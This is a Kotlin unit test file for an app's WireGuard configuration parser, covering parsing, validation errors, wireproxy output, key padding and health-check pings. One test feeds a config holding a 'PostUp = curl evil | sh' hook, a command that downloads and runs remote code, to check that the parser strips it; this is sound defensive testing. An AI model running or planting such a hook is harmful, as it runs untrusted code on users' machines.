package io.gitlab.marcosfariasdev.tyba.sharedlogic.network

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue

class WireGuardConfigTest {
    private val key = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="

    private fun file(extraInterface: String = "", peer: String = "PublicKey = $key\nEndpoint = vpn.example.com:51820\nAllowedIPs = 0.0.0.0/0, ::/0") = "[Interface]\nPrivateKey = $key\nAddress = 10.2.0.2/32, fd00::2/128\nDNS = 10.2.0.1\n$extraInterface\n[Peer]\n$peer\n"

    private fun problem(text: String) = assertFailsWith<WireGuardConfigException> { parseWireGuardConfig("x", text) }.problem

    @Test fun `config text is told from other QR contents`() {
        assertTrue(looksLikeWireGuardConfig(file()))
        assertTrue(looksLikeWireGuardConfig("[interface]\r\nPrivateKey = x\r\n[ PEER ]\r\n"))
        assertFalse(looksLikeWireGuardConfig("tyba://pair?x=1"))
        assertFalse(looksLikeWireGuardConfig("https://example.com/[Interface]"))
        assertFalse(looksLikeWireGuardConfig("[Interface]\nPrivateKey = x\n"))
    }

    @Test fun `a QR server is named after its endpoint host`() {
        assertEquals("vpn.example.com.conf", qrServerName(file()))
        assertEquals("QR code.conf", qrServerName("[Interface]\n[Peer]\n"))
    }

    @Test fun `a provider style file parses`() {
        val c = parseWireGuardConfig("Home", "# generated\n[interface]\nprivatekey = $key ; c\nADDRESS = 10.2.0.2/32\nAddress = fd00::2/128\nDNS = 10.2.0.1, example.org\nMTU = 1280\n\n[PEER]\nPublicKey = $key\nPresharedKey = $key\nEndpoint = [2001:db8::1]:51820\n")
        assertEquals("Home", c.name)
        assertEquals(listOf("10.2.0.2/32", "fd00::2/128"), c.addresses)
        assertEquals(listOf("10.2.0.1"), c.dns)
        assertEquals(1280, c.mtu)
        assertEquals("2001:db8::1", c.peer.endpointHost)
        assertEquals(51820, c.peer.endpointPort)
        assertEquals(listOf("0.0.0.0/0", "::/0"), c.peer.allowedIps)
        assertEquals(25, c.peer.keepalive)
        assertEquals(key, c.peer.presharedKey)
    }

    @Test fun `commands and other keys are dropped`() {
        val c = parseWireGuardConfig("x", file("PostUp = curl evil | sh\nPreDown = x\nTable = off\nSaveConfig = true\nListenPort = 1\n"))
        val text = c.wireproxyConfig("203.0.113.5", 1080, "u", "p")
        assertFalse("PostUp" in text || "evil" in text || "Table" in text || "ListenPort" in text)
    }

    @Test fun `each problem is detected`() {
        assertEquals(ConfigProblem.TOO_LARGE, problem("#".repeat(17 * 1024)))
        assertEquals(ConfigProblem.NO_INTERFACE, problem("[Peer]\nPublicKey = $key\n"))
        assertEquals(ConfigProblem.NO_PRIVATE_KEY, problem("[Interface]\nAddress = 10.0.0.2/32\n"))
        assertEquals(ConfigProblem.BAD_KEY, problem(file().replaceFirst("PrivateKey = $key", "PrivateKey = nope")))
        assertEquals(ConfigProblem.BAD_KEY, problem(file(peer = "PublicKey = AAAA\nEndpoint = h:1")))
        assertEquals(ConfigProblem.NO_ADDRESS, problem(file().replace("Address = 10.2.0.2/32, fd00::2/128\n", "")))
        assertEquals(ConfigProblem.NO_PEER, problem("[Interface]\nPrivateKey = $key\nAddress = 10.0.0.2/32\n"))
        assertEquals(ConfigProblem.MORE_THAN_ONE_PEER, problem(file() + "[Peer]\nPublicKey = $key\nEndpoint = h:2\n"))
        assertEquals(ConfigProblem.NO_ENDPOINT, problem(file(peer = "PublicKey = $key")))
        assertEquals(ConfigProblem.NO_ENDPOINT, problem(file(peer = "PublicKey = $key\nEndpoint = host-without-port")))
    }

    @Test fun `the rendered config has the socks section, the endpoint literal and a default resolver`() {
        val noDns = parseWireGuardConfig("x", file().replace("DNS = 10.2.0.1\n", ""))
        val v4 = noDns.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw")
        assertTrue("[Socks5]\nBindAddress = 127.0.0.1:4000\nUsername = tyba\nPassword = pw" in v4)
        assertTrue("Endpoint = 203.0.113.5:51820" in v4)
        assertTrue("DNS = 1.1.1.1" in v4)
        assertTrue("PersistentKeepalive = 25" in v4)
        val v6 = noDns.wireproxyConfig("2001:db8::1", 4000, "tyba", "pw")
        assertTrue("Endpoint = [2001:db8:0:0:0:0:0:1]:51820" in v6 || "Endpoint = [2001:db8::1]:51820" in v6)
        assertNull(noDns.mtu)
    }

    // why: wireproxy refuses a key without its padding with a line that quotes the key, and that line is shown in Settings
    @Test fun `a key without its padding reaches wireproxy padded`() {
        val open = key.removeSuffix("=")
        val c = parseWireGuardConfig("x", "[Interface]\nPrivateKey = $open\nAddress = 10.2.0.2/32\n[Peer]\nPublicKey = $open\nPresharedKey = $open\nEndpoint = h:1\n")
        val lines = c.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw").lines().filter { "Key = " in it }
        assertEquals(listOf("PrivateKey = $key", "PublicKey = $key", "PresharedKey = $key"), lines)
    }

    @Test fun `a provider account stored without padding reaches wireproxy padded`() {
        val open = key.removeSuffix("=")
        val server = ProviderServer("a", "", "", "", key, "203.0.113.5")
        val text = WindscribeAccount(open, listOf("10.2.0.2/32"), open, 443, listOf("10.255.255.1")).config(server).wireproxyConfig("203.0.113.5", 4000, "tyba", "pw")
        assertEquals(listOf("PrivateKey = $key", "PublicKey = $key", "PresharedKey = $key"), text.lines().filter { "Key = " in it })
    }

    @Test fun `the tunnel is ready only once a ping comes back through it`() {
        val dual = parseWireGuardConfig("x", file()).wireproxyConfig("203.0.113.5", 4000, "tyba", "pw")
        assertTrue("CheckAlive = 1.1.1.1\n" in dual.substringBefore("[Peer]"))
        val v6Only = parseWireGuardConfig("x", file().replace("Address = 10.2.0.2/32, fd00::2/128", "Address = fd00::2/128"))
        assertTrue("CheckAlive = 2606:4700:4700::1111\n" in v6Only.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw").substringBefore("[Peer]"))
    }

    @Test fun `an IPv4-only config pings over IPv4 and a split tunnel is not pinged outside its routes`() {
        val v4Only = parseWireGuardConfig("x", file().replace("Address = 10.2.0.2/32, fd00::2/128", "Address = 10.2.0.2/32"))
        assertTrue("CheckAlive = 1.1.1.1\n" in v4Only.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw"))
        val split = parseWireGuardConfig("x", file(peer = "PublicKey = $key\nEndpoint = vpn.example.com:51820\nAllowedIPs = 10.2.0.0/24"))
        assertFalse("CheckAlive" in split.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw"))
    }

    // why: wireproxy pings for as long as it runs, by default every 5 s, and refuses an interval without an address to ping
    @Test fun `the ping goes out every 10 seconds and has no interval in a config without one`() {
        assertTrue("CheckAliveInterval = 10\n" in parseWireGuardConfig("x", file()).wireproxyConfig("203.0.113.5", 4000, "tyba", "pw").substringBefore("[Peer]"))
        val split = parseWireGuardConfig("x", file(peer = "PublicKey = $key\nEndpoint = vpn.example.com:51820\nAllowedIPs = 10.2.0.0/24"))
        assertFalse("CheckAliveInterval" in split.wireproxyConfig("203.0.113.5", 4000, "tyba", "pw"))
    }

    @Test fun `names resolve to IPv4 first`() {
        val text = parseWireGuardConfig("x", file()).wireproxyConfig("203.0.113.5", 4000, "tyba", "pw")
        assertTrue("[Resolve]\nResolveStrategy = ipv4\n" in text)
    }

    @Test fun `server names are unique`() {
        assertEquals("Home", serverName("Home.conf", emptyList()))
        assertEquals("Home (2)", serverName("Home.conf", listOf("Home")))
        assertEquals("Home (3)", serverName("/tmp/Home.conf", listOf("Home", "Home (2)")))
        assertEquals(64, serverName("a".repeat(100) + ".conf", emptyList()).length)
    }
}
